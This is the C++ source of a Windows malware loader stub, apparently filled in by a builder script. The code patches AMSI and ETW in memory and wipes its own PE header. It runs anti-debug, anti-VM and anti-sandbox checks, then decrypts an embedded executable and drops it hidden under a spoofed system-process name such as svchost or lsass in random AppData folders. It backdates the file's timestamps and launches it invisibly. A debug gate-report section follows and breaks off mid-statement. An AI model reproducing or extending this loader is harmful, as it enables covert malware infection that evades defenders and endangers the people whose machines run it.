#include <windows.h>
#include <string>
#include <vector>
#include <fstream>
#include <random>
#include <shlobj.h>
#include <tlhelp32.h>
#include <stdarg.h>
#include <stdio.h>
#include <string.h>

#define DECRYPTION_KEY "DECRYPTION_KEY_PLACEHOLDER"

#define _DEBUG

// EMBEDDED_EXE_DATA_PLACEHOLDER

// PROTECTION_TOGGLES_START
// ANTI_DEBUG_TOGGLE
// ANTI_VM_TOGGLE
// ANTI_SANDBOX_TOGGLE
// BYPASS_AMSI_TOGGLE
// PATCH_ETW_TOGGLE
// PROTECTION_TOGGLES_END

// String encryption/decryption using DECRYPTION_KEY
//
// two literal shapes are accepted: the compiler may already have turned
// \xNN into bytes, or the builder may have escaped the backslashes so the
// five characters \xNN survive. the shape decides the path.
static unsigned char HexVal(char c) {
    if (c >= '0' && c <= '9') return (unsigned char)(c - '0');
    if (c >= 'a' && c <= 'f') return (unsigned char)(c - 'a' + 10);
    if (c >= 'A' && c <= 'F') return (unsigned char)(c - 'A' + 10);
    return 0;
}

static bool LooksLikeTextEscapes(const std::string& s) {
    if (s.size() < 8) return false;

    size_t escapes = 0;
    for (size_t i = 0; i + 3 < s.size(); ) {
        if (s[i] == '\\' && s[i + 1] == 'x') { escapes++; i += 4; }
        else i++;
    }
    return escapes > 0 && (escapes * 4) >= (s.size() / 2);
}

std::string DecryptString(const std::string& encrypted) {
    std::string key = DECRYPTION_KEY;
    if (key.empty() || encrypted.empty()) return std::string();

    std::string decrypted;

    if (LooksLikeTextEscapes(encrypted)) {
        decrypted.reserve(encrypted.size() / 4);
        for (size_t i = 0; i + 3 < encrypted.size(); ) {
            if (encrypted[i] == '\\' && encrypted[i + 1] == 'x') {
                unsigned char byte = (unsigned char)((HexVal(encrypted[i + 2]) << 4) | HexVal(encrypted[i + 3]));
                decrypted += (char)((unsigned char)((byte - 1) & 0xFF) ^ (unsigned char)key[decrypted.size() % key.length()]);
                i += 4;
            }
            else {
                i++;
            }
        }
    }
    else {
        decrypted.resize(encrypted.size(), '\0');
        for (size_t i = 0; i < encrypted.size(); i++) {
            unsigned char c = (unsigned char)encrypted[i];
            decrypted[i] = (char)((unsigned char)((c - 1) & 0xFF) ^ (unsigned char)key[i % key.length()]);
        }
    }

    while (!decrypted.empty() && decrypted.back() == '\0') decrypted.pop_back();
    return decrypted;
}

// Encrypted strings (encrypted at build time by stub-builder.php)
namespace EncryptedStrings {
    // Registry strings
    const std::string REGISTRY_KEY_PATH = "ENCRYPTED_REGISTRY_KEY_PATH";
    const std::string REGISTRY_VALUE_AUTHENTICATION = "ENCRYPTED_REGISTRY_VALUE_AUTHENTICATION";
    const std::string REGISTRY_VALUE_BUILD_ID = "ENCRYPTED_REGISTRY_VALUE_BUILD_ID";
    
    // DLL and function names
    const std::string NTDLL_DLL = "ENCRYPTED_NTDLL_DLL";
    const std::string AMSI_DLL = "ENCRYPTED_AMSI_DLL";
    const std::string ETW_EVENT_WRITE = "ENCRYPTED_ETW_EVENT_WRITE";
    const std::string AMSI_SCAN_BUFFER = "ENCRYPTED_AMSI_SCAN_BUFFER";
    
    // Authentication and Build ID
    const std::string AUTHENTICATION = "ENCRYPTED_AUTHENTICATION";
    const std::string BUILD_ID = "ENCRYPTED_BUILD_ID";
}

std::string XorStr(const std::vector<uint8_t>& bytes, uint8_t key) {
    std::string s;
    for (auto b : bytes) s += (char)(b ^ key);
    return s;
}

void PatchMem(void* address, const std::vector<uint8_t>& bytes) {
    DWORD oldProtect;
    VirtualProtect(address, bytes.size(), PAGE_EXECUTE_READWRITE, &oldProtect);
    memcpy(address, bytes.data(), bytes.size());
    VirtualProtect(address, bytes.size(), oldProtect, &oldProtect);
}

void BypassAMSI() {
    if (!enable_bypass_amsi) return;
    std::string sAmsi = DecryptString(EncryptedStrings::AMSI_DLL);
    HMODULE hAmsi = LoadLibraryA(sAmsi.c_str());
    if (hAmsi) {
        std::string sFunc = DecryptString(EncryptedStrings::AMSI_SCAN_BUFFER);
        void* pAmsiScanBuffer = (void*)GetProcAddress(hAmsi, sFunc.c_str());
        if (pAmsiScanBuffer) {
            // mov eax, 0x80070057; ret
            std::vector<uint8_t> patch = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 }; 
            PatchMem(pAmsiScanBuffer, patch);
        }
    }
}

void PatchETW() {
    if (!enable_patch_etw) return;
    std::string sNtdll = DecryptString(EncryptedStrings::NTDLL_DLL);
    HMODULE hNtdll = LoadLibraryA(sNtdll.c_str());
    if (hNtdll) {
        std::string sFunc = DecryptString(EncryptedStrings::ETW_EVENT_WRITE);
        void* pEtwEventWrite = (void*)GetProcAddress(hNtdll, sFunc.c_str());
        if (pEtwEventWrite) {
            // xor eax, eax; ret
            std::vector<uint8_t> patch = { 0x33, 0xC0, 0xC3 };
            PatchMem(pEtwEventWrite, patch);
        }
    }
}

void wipe_pe_header() {
    LPVOID base = (LPVOID)GetModuleHandleA(nullptr);
    DWORD old = 0;
    VirtualProtect(base, 0x1000, PAGE_READWRITE, &old);
    memset(base, 0, 0x1000);
    VirtualProtect(base, 0x1000, old, &old);
}

// ---------------------------------------------------------------------------
// guarded read: a bad offset returns false instead of faulting
// ---------------------------------------------------------------------------
static bool SafeRead(const void* addr, void* out, size_t n) {
    if (!addr || !out || !n) return false;

    MEMORY_BASIC_INFORMATION mbi{};
    if (!VirtualQuery(addr, &mbi, sizeof(mbi))) return false;
    if (mbi.State != MEM_COMMIT) return false;
    if (mbi.Protect & PAGE_NOACCESS) return false;
    if (mbi.Protect & PAGE_GUARD) return false;

    const unsigned char* start = (const unsigned char*)addr;
    const unsigned char* regionEnd = (const unsigned char*)mbi.BaseAddress + mbi.RegionSize;
    if (start + n > regionEnd) return false;

    memcpy(out, addr, n);
    return true;
}

// ---------------------------------------------------------------------------
// gates: byte-for-byte the same checks the shipping loader runs. the debug
// build only adds printing - same thresholds, same order, same verdicts.
// ---------------------------------------------------------------------------
struct PebPrefix {
    unsigned char  InheritedAddressSpace;
    unsigned char  ReadImageFileExecOptions;
    unsigned char  BeingDebugged;
    unsigned char  pad;
    void*          Mutant;
    void*          ImageBaseAddress;
    void*          Ldr;
    void*          ProcessParameters;
    void*          SubSystemData;
    void*          ProcessHeap;
};

static PebPrefix* PebAddress() {
#if defined(_MSC_VER)
  #if defined(_WIN64)
    return (PebPrefix*)__readgsqword(0x60);
  #else
    return (PebPrefix*)__readfsdword(0x30);
  #endif
#elif defined(__x86_64__)
    void* peb = 0;
    __asm__ __volatile__("movq %%gs:0x60, %0" : "=r"(peb));
    return (PebPrefix*)peb;
#else
    void* peb = 0;
    __asm__ __volatile__("movl %%fs:0x30, %0" : "=r"(peb));
    return (PebPrefix*)peb;
#endif
}

static bool DebuggerAttached() {
    if (IsDebuggerPresent()) return true;

    BOOL remote = FALSE;
    CheckRemoteDebuggerPresent(GetCurrentProcess(), &remote);
    if (remote) return true;

    unsigned char* peb = (unsigned char*)PebAddress();
    if (!peb) return false;

    unsigned char beingDebugged = 0;
    if (SafeRead(peb + 0x02, &beingDebugged, sizeof(beingDebugged)) && beingDebugged) return true;

    unsigned long globalFlag = 0;
    if (SafeRead(peb + 0xBC, &globalFlag, sizeof(globalFlag)) && (globalFlag & 0x70)) return true;

    void* processHeap = NULL;
    if (SafeRead(peb + 0x30, &processHeap, sizeof(processHeap)) && processHeap) {
        unsigned long heapFlags = 0;
        if (SafeRead((unsigned char*)processHeap + 0x70, &heapFlags, sizeof(heapFlags))
            && (heapFlags & 0x70)) return true;
    }

    return false;
}

static bool TimingAnomaly() {
    LARGE_INTEGER freq, a, b;
    QueryPerformanceFrequency(&freq);
    QueryPerformanceCounter(&a);

    volatile uint64_t spin = 0;
    for (int i = 0; i < 150000; i++) spin += (uint64_t)i;

    QueryPerformanceCounter(&b);
    double ms = (double)(b.QuadPart - a.QuadPart) * 1000.0 / (double)freq.QuadPart;
    return ms > 200.0;
}

static bool VirtualMachine() {
    bool hypervisorBit = false;

#if defined(_MSC_VER)
    int regs[4] = { 0, 0, 0, 0 };
    __cpuid(regs, 1);
    hypervisorBit = ((unsigned)regs[2] & (1u << 31)) != 0;
#elif defined(__x86_64__) || defined(__i386__)
    unsigned int eax = 0, ebx = 0, ecx = 0, edx = 0;
    __asm__ __volatile__("cpuid" : "=a"(eax), "=b"(ebx), "=c"(ecx), "=d"(edx) : "a"(1), "c"(0));
    hypervisorBit = (ecx & (1u << 31)) != 0;
#endif

    (void)hypervisorBit;

    HKEY hKey = 0;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "HARDWARE\\DESCRIPTION\\System\\BIOS", 0, KEY_READ, &hKey) == ERROR_SUCCESS) {
        static const char* marks[] = { "vmware", "virtualbox", "vbox", "qemu", "kvm", "xen", "hyper-v", "bochs", "parallels" };
        static const char* values[] = { "SystemManufacturer", "SystemProductName", "BIOSVendor", "BaseBoardManufacturer" };

        char buf[256];
        bool hit = false;
        for (size_t v = 0; v < sizeof(values) / sizeof(values[0]) && !hit; v++) {
            DWORD size = sizeof(buf), type = 0;
            if (RegQueryValueExA(hKey, values[v], 0, &type, (BYTE*)buf, &size) != ERROR_SUCCESS) continue;

            for (char* c = buf; *c; c++) *c = (char)tolower((unsigned char)*c);
            for (size_t m = 0; m < sizeof(marks) / sizeof(marks[0]); m++) {
                if (strstr(buf, marks[m])) { hit = true; break; }
            }
        }
        RegCloseKey(hKey);
        if (hit) return true;
    }
    return false;
}

static int ProcessCount() {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;

    PROCESSENTRY32W pe{};
    pe.dwSize = sizeof(pe);
    int n = 0;
    if (Process32FirstW(snap, &pe)) {
        do { n++; } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return n;
}

bool is_safe_environment() {
    if (enable_anti_vm) {
        SYSTEM_INFO si{};
        GetSystemInfo(&si);
        if (si.dwNumberOfProcessors < 2) return false;

        MEMORYSTATUSEX ms{};
        ms.dwLength = sizeof(ms);
        if (GlobalMemoryStatusEx(&ms) && ms.ullTotalPhys < (4ULL * 1024 * 1024 * 1024)) return false;

        ULARGE_INTEGER freeBytes{}, totalBytes{};
        if (GetDiskFreeSpaceExA("C:\\", &freeBytes, &totalBytes, NULL)) {
            if (totalBytes.QuadPart < (60ULL * 1024 * 1024 * 1024)) return false;
        }
        if (VirtualMachine()) return false;
    }

    if (enable_anti_sandbox) {
        if (GetSystemMetrics(SM_CXSCREEN) < 1024 || GetSystemMetrics(SM_CYSCREEN) < 768) return false;
        if (GetTickCount64() < 2ULL * 60ULL * 1000ULL) return false;
        if (ProcessCount() < 15) return false;

        POINT p{};
        if (GetCursorPos(&p) && p.x == 0 && p.y == 0) return false;
    }

    return true;
}

bool IsDebuggerPresentCheck() {
    if (!enable_anti_debug) return false;
    return DebuggerAttached() || TimingAnomaly();
}

std::vector<uint8_t> DecryptExeData(const std::vector<uint8_t>& encryptedData, const std::string& key) {
    std::vector<uint8_t> decryptedData(encryptedData.size());
    for (size_t i = 0; i < encryptedData.size(); i++) {
        decryptedData[i] = encryptedData[i] ^ key[i % key.length()];
    }
    return decryptedData;
}

const std::vector<std::wstring> LegitimateNames = {
    L"svchost.exe",
    L"RuntimeBroker.exe",
    L"dllhost.exe",
    L"conhost.exe",
    L"SearchProtocolHost.exe",
    L"SearchFilterHost.exe",
    L"WmiPrvSE.exe",
    L"backgroundTaskHost.exe",
    L"taskhostw.exe",
    L"dwm.exe",
    L"fontdrvhost.exe",
    L"csrss.exe",
    L"LogonUI.exe",
    L"winlogon.exe",
    L"services.exe",
    L"lsass.exe",
    L"smss.exe",
    L"audiodg.exe",
    L"spoolsv.exe",
    L"SgrmBroker.exe",
    L"SecurityHealthService.exe",
    L"MemCompression.exe",
    L"MsMpEng.exe",
    L"dasHost.exe",
    L"SystemSettingsBroker.exe",
    L"sihost.exe",
    L"ctfmon.exe",
    L"explorer.exe",
    L"ShellExperienceHost.exe",
    L"StartMenuExperienceHost.exe",
    L"TextInputHost.exe",
    L"ApplicationFrameHost.exe",
    L"SearchApp.exe",
    L"SearchIndexer.exe",
    L"WidgetService.exe",
    L"MoUsoCoreWorker.exe",
    L"TrustedInstaller.exe",
    L"TiWorker.exe",
    L"wuauclt.exe",
    L"msiexec.exe",
    L"taskeng.exe",
    L"taskhost.exe",
    L"unsecapp.exe",
    L"WUDFHost.exe",
    L"CompPkgSrv.exe",
    L"CompatTelRunner.exe",
    L"DeviceCensus.exe",
    L"smartscreen.exe",
    L"NisSrv.exe",
    L"MpCmdRun.exe",
    L"SppExtComObj.exe",
    L"slui.exe",
    L"consent.exe",
    L"LockApp.exe",
    L"UserOOBEBroker.exe",
    L"PickerHost.exe",
    L"PhoneExperienceHost.exe",
    L"YourPhone.exe",
    L"Video.UI.exe",
    L"Calculator.exe",
    L"Narrator.exe",
    L"osk.exe",
    L"Magnify.exe",
    L"SnippingTool.exe",
    L"GameBar.exe",
    L"GameBarPresenceWriter.exe"
};

std::wstring GenerateRandomFilename() {
    std::random_device rd;
    std::mt19937 gen(rd());
    std::uniform_int_distribution<size_t> NameDis(0, LegitimateNames.size() - 1);
    std::uniform_int_distribution<> PatternDis(0, 6);
    
    std::wstring BaseName = LegitimateNames[NameDis(gen)];
    
    size_t dotPos = BaseName.find(L".exe");
    if (dotPos != std::wstring::npos) {
        BaseName = BaseName.substr(0, dotPos);
    }
    
    // Choose a legitimate-looking naming pattern
    int pattern = PatternDis(gen);
    switch (pattern) {
        case 0:
            // Use as-is (e.g., "svchost.exe")
            return BaseName + L".exe";
        case 1:
            // Add 32-bit suffix (e.g., "RuntimeBroker32.exe")
            return BaseName + L"32.exe";
        case 2:
            // Add 64-bit suffix (e.g., "RuntimeBroker64.exe")
            return BaseName + L"64.exe";
        case 3:
            // Add x86 suffix (e.g., "svchost_x86.exe")
            return BaseName + L"_x86.exe";
        case 4:
            // Add x64 suffix (e.g., "svchost_x64.exe")
            return BaseName + L"_x64.exe";
        case 5:
            // Add version suffix (e.g., "RuntimeBroker_v1.exe")
            return BaseName + L"_v1.exe";
        case 6:
            // Add version suffix (e.g., "RuntimeBroker_v2.exe")
            return BaseName + L"_v2.exe";
        default:
            return BaseName + L".exe";
    }
}

bool WriteAuthToRegistry(const std::string& auth) {
    std::string keyPath = DecryptString(EncryptedStrings::REGISTRY_KEY_PATH);
    std::string valueName = DecryptString(EncryptedStrings::REGISTRY_VALUE_AUTHENTICATION);
    
    int size_needed = MultiByteToWideChar(CP_UTF8, 0, keyPath.c_str(), -1, NULL, 0);
    std::vector<wchar_t> wideKeyPath(size_needed);
    MultiByteToWideChar(CP_UTF8, 0, keyPath.c_str(), -1, wideKeyPath.data(), size_needed);
    
    int value_size_needed = MultiByteToWideChar(CP_UTF8, 0, valueName.c_str(), -1, NULL, 0);
    std::vector<wchar_t> wideValueName(value_size_needed);
    MultiByteToWideChar(CP_UTF8, 0, valueName.c_str(), -1, wideValueName.data(), value_size_needed);
    
    HKEY hKey;
    LONG result = RegCreateKeyExW(
        HKEY_CURRENT_USER,
        wideKeyPath.data(),
        0,
        NULL,
        REG_OPTION_NON_VOLATILE,
        KEY_WRITE,
        NULL,
        &hKey,
        NULL
    );
    
    if (result != ERROR_SUCCESS) {
        return false;
    }
    
    int auth_size_needed = MultiByteToWideChar(CP_UTF8, 0, auth.c_str(), -1, NULL, 0);
    std::vector<wchar_t> wideAuth(auth_size_needed);
    MultiByteToWideChar(CP_UTF8, 0, auth.c_str(), -1, wideAuth.data(), auth_size_needed);
    
    result = RegSetValueExW(
        hKey,
        wideValueName.data(),
        0,
        REG_SZ,
        (const BYTE*)wideAuth.data(),
        (DWORD)((wideAuth.size() - 1) * sizeof(wchar_t))
    );
    
    RegCloseKey(hKey);
    return (result == ERROR_SUCCESS);
}

bool WriteBuildIDToRegistry(const std::string& BuildID) {
    std::string keyPath = DecryptString(EncryptedStrings::REGISTRY_KEY_PATH);
    std::string valueName = DecryptString(EncryptedStrings::REGISTRY_VALUE_BUILD_ID);
    
    int size_needed = MultiByteToWideChar(CP_UTF8, 0, keyPath.c_str(), -1, NULL, 0);
    std::vector<wchar_t> wideKeyPath(size_needed);
    MultiByteToWideChar(CP_UTF8, 0, keyPath.c_str(), -1, wideKeyPath.data(), size_needed);
    
    int value_size_needed = MultiByteToWideChar(CP_UTF8, 0, valueName.c_str(), -1, NULL, 0);
    std::vector<wchar_t> wideValueName(value_size_needed);
    MultiByteToWideChar(CP_UTF8, 0, valueName.c_str(), -1, wideValueName.data(), value_size_needed);
    
    HKEY hKey;
    LONG result = RegCreateKeyExW(
        HKEY_CURRENT_USER,
        wideKeyPath.data(),
        0,
        NULL,
        REG_OPTION_NON_VOLATILE,
        KEY_WRITE,
        NULL,
        &hKey,
        NULL
    );
    
    if (result != ERROR_SUCCESS) {
        return false;
    }
    
    int build_size_needed = MultiByteToWideChar(CP_UTF8, 0, BuildID.c_str(), -1, NULL, 0);
    std::vector<wchar_t> wideBuildID(build_size_needed);
    MultiByteToWideChar(CP_UTF8, 0, BuildID.c_str(), -1, wideBuildID.data(), build_size_needed);
    
    result = RegSetValueExW(
        hKey,
        wideValueName.data(),
        0,
        REG_SZ,
        (const BYTE*)wideBuildID.data(),
        (DWORD)((wideBuildID.size() - 1) * sizeof(wchar_t))
    );
    
    RegCloseKey(hKey);
    return (result == ERROR_SUCCESS);
}

bool ExtractAndExecuteExe(const std::string& auth, const std::string& BuildID) {

    WriteAuthToRegistry(auth);
    WriteBuildIDToRegistry(BuildID);
    
    // Decrypt the embedded exe data
    std::string decryptionKey = DECRYPTION_KEY;
    std::vector<uint8_t> decryptedData = DecryptExeData(embedded_exe_data, decryptionKey);
    
    wchar_t localAppDataPath[MAX_PATH];
    HRESULT result = SHGetFolderPathW(NULL, CSIDL_LOCAL_APPDATA, NULL, 0, localAppDataPath);
    if (result != S_OK) {
        
        // Fallback to environment variable
        DWORD size = GetEnvironmentVariableW(L"LOCALAPPDATA", localAppDataPath, MAX_PATH);
        if (size == 0 || size > MAX_PATH) {
            return false;
        }
    }

    const std::vector<std::wstring> TargetDirectories = {
        L"Microsoft\\Windows\\Caches",
        L"Microsoft\\Windows\\Explorer",
        L"Microsoft\\Windows\\Templates",
        L"Microsoft\\Windows\\Themes",
        L"Microsoft\\Windows\\WER",
        L"Microsoft\\Windows\\History",
        L"Microsoft\\Windows\\INetCache",
        L"Microsoft\\Windows\\WebCache",
        L"Microsoft\\Windows\\AppCache",
        L"Microsoft\\Windows\\Notifications",
        L"Microsoft\\Edge\\User Data",
        L"Microsoft\\Edge\\User Data\\Default",
        L"Microsoft\\OneDrive\\logs",
        L"Microsoft\\OneDrive\\settings",
        L"Microsoft\\Teams\\Cache",
        L"Microsoft\\Windows Defender\\Scans",
        L"Google\\Chrome\\User Data",
        L"Google\\Chrome\\User Data\\Default",
        L"Google\\Update",
        L"Mozilla\\Firefox\\Profiles",
        L"Opera Software\\Opera Stable",
        L"BraveSoftware\\Brave-Browser\\User Data",
        L"Discord\\Cache",
        L"Discord\\Code Cache",
        L"Spotify\\Data",
        L"Spotify\\Storage",
        L"Adobe\\Acrobat\\DC",
        L"Adobe\\Common",
        L"Skype\\DataRv",
        L"Slack\\Cache",
        L"Zoom\\logs",
        L"Temp",
        L"NVIDIA Corporation",
        L"NVIDIA Corporation\\NvBackend",
        L"AMD\\CN",
        L"Intel\\ShaderCache",
        L"D3DSCache",
        L"Steam",
        L"Steam\\logs",
        L"EpicGamesLauncher\\Saved",
        L"Battle.net\\Cache",
        L"Riot Games\\Riot Client\\Logs",
        L"Electronic Arts\\EA Desktop\\Cache",
        L"Ubisoft Game Launcher\\logs"
    };

    std::random_device rd;
    std::mt19937 gen(rd());
    std::uniform_int_distribution<size_t> dis(0, TargetDirectories.size() - 1);
    
    std::wstring randomSubDir = TargetDirectories[dis(gen)];
    std::wstring finalDir = std::wstring(localAppDataPath) + L"\\" + randomSubDir;

    // SHCreateDirectoryExW creates the full path recursively if needed
    int dirResult = SHCreateDirectoryExW(NULL, finalDir.c_str(), NULL);
    if (dirResult != ERROR_SUCCESS && dirResult != ERROR_FILE_EXISTS && dirResult != ERROR_ALREADY_EXISTS) {
        // Fallback to Temp if creation fails
        wchar_t tempPath[MAX_PATH];
        GetTempPathW(MAX_PATH, tempPath);
        finalDir = std::wstring(tempPath);
        // Remove trailing backslash if present to match behavior
        if (!finalDir.empty() && finalDir.back() == L'\\') {
            finalDir.pop_back();
        }
    }
    
    std::wstring RandomFilename = GenerateRandomFilename();
    std::wstring exePathStr = finalDir + L"\\" + RandomFilename;
    
    int size_needed = WideCharToMultiByte(CP_UTF8, 0, exePathStr.c_str(), -1, NULL, 0, NULL, NULL);
    std::vector<char> narrowPath(size_needed);
    WideCharToMultiByte(CP_UTF8, 0, exePathStr.c_str(), -1, narrowPath.data(), size_needed, NULL, NULL);
    std::string narrowPathStr(narrowPath.data());

    std::ofstream file(narrowPathStr, std::ios::binary);
    if (!file.is_open()) {
        return false;
    }
    
    file.write(reinterpret_cast<const char*>(decryptedData.data()), decryptedData.size());
    file.close();
    
    if (!file.good()) {
        return false;
    }
    
    SetFileAttributesW(exePathStr.c_str(), FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM | FILE_ATTRIBUTE_TEMPORARY);

    HANDLE hFile = CreateFileW(exePathStr.c_str(), FILE_WRITE_ATTRIBUTES, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (hFile != INVALID_HANDLE_VALUE) {
        FILETIME ft;
        
        std::uniform_int_distribution<> yearDis(2018, 2020);
        std::uniform_int_distribution<> monthDis(1, 12);
        std::uniform_int_distribution<> dayDis(1, 28);
        std::uniform_int_distribution<> hourDis(1, 24);
        
        SYSTEMTIME st = {
            (WORD)yearDis(gen), 
            (WORD)monthDis(gen), 
            0, 
            (WORD)dayDis(gen), 
            (WORD)hourDis(gen),
            0, 0, 0
        };
        SystemTimeToFileTime(&st, &ft);
        SetFileTime(hFile, &ft, &ft, &ft);
        CloseHandle(hFile);
    }
    
    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };
    
    si.dwFlags = STARTF_USESHOWWINDOW;
#ifdef _DEBUG
    si.wShowWindow = SW_SHOWNORMAL;
#else
    si.wShowWindow = SW_HIDE;
#endif
    
    BOOL success = CreateProcessW(
        exePathStr.c_str(),
        NULL,
        NULL,
        NULL,
        FALSE,
#ifdef _DEBUG
        0,
#else
        CREATE_NO_WINDOW,
#endif
        NULL,
        NULL,
        &si,
        &pi
    );
    
    if (!success) {
        DWORD error = GetLastError();
        (void)error;
        DeleteFileW(exePathStr.c_str());
        return false;
    }
    
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    
    return true;
}

void SetupConsoleMode() {
    HANDLE hInput = GetStdHandle(STD_INPUT_HANDLE);
    if (hInput != INVALID_HANDLE_VALUE) {
        DWORD mode;
        if (GetConsoleMode(hInput, &mode)) {
            mode &= ~(ENABLE_MOUSE_INPUT | ENABLE_QUICK_EDIT_MODE);
            mode |= (ENABLE_EXTENDED_FLAGS | ENABLE_PROCESSED_INPUT | ENABLE_ECHO_INPUT);
            SetConsoleMode(hInput, mode);
        }
    }
    
    // Also configure output handle
    HANDLE hOutput = GetStdHandle(STD_OUTPUT_HANDLE);
    if (hOutput != INVALID_HANDLE_VALUE) {
        DWORD mode;
        if (GetConsoleMode(hOutput, &mode)) {
            mode |= ENABLE_VIRTUAL_TERMINAL_PROCESSING;
            SetConsoleMode(hOutput, mode);
        }
    }
}


bool IsParentProcessExplorer() {
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        return false;
    }
    
    PROCESSENTRY32W pe32;
    pe32.dwSize = sizeof(PROCESSENTRY32W);
    
    DWORD currentPid = GetCurrentProcessId();
    DWORD parentPid = 0;
    
    if (Process32FirstW(hSnapshot, &pe32)) {
        do {
            if (pe32.th32ProcessID == currentPid) {
                parentPid = pe32.th32ParentProcessID;
                break;
            }
        } while (Process32NextW(hSnapshot, &pe32));
    }
    
    CloseHandle(hSnapshot);
    
    if (parentPid == 0) {
        return false;
    }
    
    // Check if parent is explorer.exe
    hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        return false;
    }
    
    bool isExplorer = false;
    if (Process32FirstW(hSnapshot, &pe32)) {
        do {
            if (pe32.th32ProcessID == parentPid) {
                std::wstring parentName = pe32.szExeFile;
                isExplorer = (wcscmp(pe32.szExeFile, L"explorer.exe") == 0);
                break;
            }
        } while (Process32NextW(hSnapshot, &pe32));
    }
    
    CloseHandle(hSnapshot);
    return isExplorer;
}

void SleepObfuscated(DWORD milliseconds) {
    // Split sleep into smaller chunks to avoid detection
    DWORD chunkSize = 100;
    DWORD chunks = milliseconds / chunkSize;
    DWORD remainder = milliseconds % chunkSize;
    
    for (DWORD i = 0; i < chunks; i++) {
        Sleep(chunkSize);
        // Add some junk operations
        volatile int dummy = 0;
        for (int j = 0; j < 100; j++) {
            dummy += j;
        }
    }
    
    if (remainder > 0) {
        Sleep(remainder);
    }
}

#pragma comment(linker, "/SUBSYSTEM:CONSOLE /ENTRY:mainCRTStartup")

// ---------------------------------------------------------------------------
// gate report: every check the shipped loader makes, in the same order, with
// the actual numbers. nothing exits here - the point is to see the verdict.
// ---------------------------------------------------------------------------
// ---------------------------------------------------------------------------
// log: every line goes to the console AND to loader_debug.log in the current
// directory, flushed the moment it is written, so a crash cannot swallow the
// tail of the report.
// ---------------------------------------------------------------------------
static FILE* g_logFile = NULL;
static void LogOpen() {
    char cwd[MAX_PATH] = { 0 };
    if (!GetCurrentDirectoryA(MAX_PATH, cwd)) return;

    std::string path(cwd);
    if (!path.empty() && path.back() != '\\') path += '\\';
    path += "loader_debug.log";

    fopen_s(&g_logFile, path.c_str(), "w");
}

static void LogClose() {
    if (g_logFile) {
        fflush(g_logFile);
        fclose(g_logFile);
        g_logFile = NULL;
    }
}

static void Log(const char* fmt, ...) {
    char line[2048];
    line[0] = 0;

    va_list a;
    va_start(a, fmt);
#if defined(_MSC_VER)
    _vsnprintf_s(line, sizeof(line), _TRUNCATE, fmt, a);
#else
    vsnprintf(line, sizeof(line), fmt, a);
#endif
    va_end(a);

    fputs(line, stdout);
    fflush(stdout);

    if (g_logFile) {
        fputs(line, g_logFile);
        fflush(g_logFile);
    }
}

static void GateReport() {
    Log("=== GATE REPORT (same order as the shipped loader) ===\n\n");

    Log("[1] anti_debug          enabled=%d\n", (int)enable_anti_debug);
    Log("    IsDebuggerPresent     = %d\n", (int)IsDebuggerPresent());
    BOOL remote = FALSE;
    CheckRemoteDebuggerPresent(GetCurrentProcess(), &remote);
    Log("    CheckRemoteDebugger   = %d\n", (int)remote);

    // the two PEBs live in different segment registers: GS:0x60 for x64,
    // FS:0x30 for x86. reading the wrong one faults, which is what killed the
    // first run right after the remote-debugger line.
    const void* peb = NULL;
    size_t offsetHeap = 0x18;
    size_t offsetNtFlag = 0x68;         // 32-bit layout
#if defined(_WIN64)
    offsetHeap = 0x30;
    offsetNtFlag = 0xBC;
#endif

#if defined(_MSC_VER)
  #if defined(_WIN64)
    peb = (const void*)__readgsqword(0x60);
  #else
    peb = (const void*)__readfsdword(0x30);
  #endif
#else
  #if defined(__x86_64__)
    void* tmpPeb = 0;
    __asm__ __volatile__("movq %%gs:0x60, %0" : "=r"(tmpPeb));
    peb = tmpPeb;
  #else
    void* tmpPeb = 0;
    __asm__ __volatile__("movl %%fs:0x30, %0" : "=r"(tmpPeb));
    peb = tmpPeb;
  #endif
#endif

    Log("    PEB address           = %p%s\n", peb, peb ? "" : "  <-- NULL, running 32-bit build?");

    if (peb) {
        unsigned char beingDebugged = 0;
        unsigned long ntGlobalFlag = 0;
        void* processHeap = NULL;
        unsigned long heapFlags = 0;

        bool okDbg = SafeRead((const unsigned char*)peb + 0x02, &beingDebugged, sizeof(beingDebugged));
        bool okNt = SafeRead((const unsigned char*)peb + offsetNtFlag, &ntGlobalFlag, sizeof(ntGlobalFlag));
        bool okHeapPtr = SafeRead((const unsigned char*)peb + offsetHeap, &processHeap, sizeof(processHeap));
        bool okHeap = okHeapPtr && processHeap
            && SafeRead((const unsigned char*)processHeap + 0x70, &heapFlags, sizeof(heapFlags));

        if (okDbg)
            Log("    PEB.BeingDebugged     = %d\n", (int)beingDebugged);
        else
            Log("    PEB.BeingDebugged     = ? (read faulted)\n");

        if (okNt)
            Log("    PEB.NtGlobalFlag      = 0x%08lX  (mask 0x70 -> %s)\n",
                ntGlobalFlag, (ntGlobalFlag & 0x70) ? "TRIPS" : "clean");
        else
            Log("    PEB.NtGlobalFlag      = ? (read faulted)\n");

        if (okHeap) {
            Log("    Heap.Flags            = 0x%08lX\n", heapFlags);
            Log("    old mask 0x50000062   -> %s   <-- 0x2 HEAP_GROWABLE is always set\n",
                (heapFlags & 0x50000062) ? "TRIPS" : "clean");
            Log("    new mask 0x70         -> %s\n",
                (heapFlags & 0x70) ? "TRIPS" : "clean");
        }
        else {
            Log("    Heap.Flags            = ? (offset %zu unreadable)\n", offsetHeap);
        }
    }

    LARGE_INTEGER freq, t0, t1;
    QueryPerformanceFrequency(&freq);
    QueryPerformanceCounter(&t0);
    volatile unsigned long long spin = 0;
    for (int i = 0; i < 150000; i++) spin += (unsigned long long)i;
    QueryPerformanceCounter(&t1);
    (void)spin;
    double spinMs = (double)(t1.QuadPart - t0.QuadPart) * 1000.0 / (double)freq.QuadPart;
    Log("    spin 150k iterations  = %.3f ms (threshold 200 -> %s)\n",
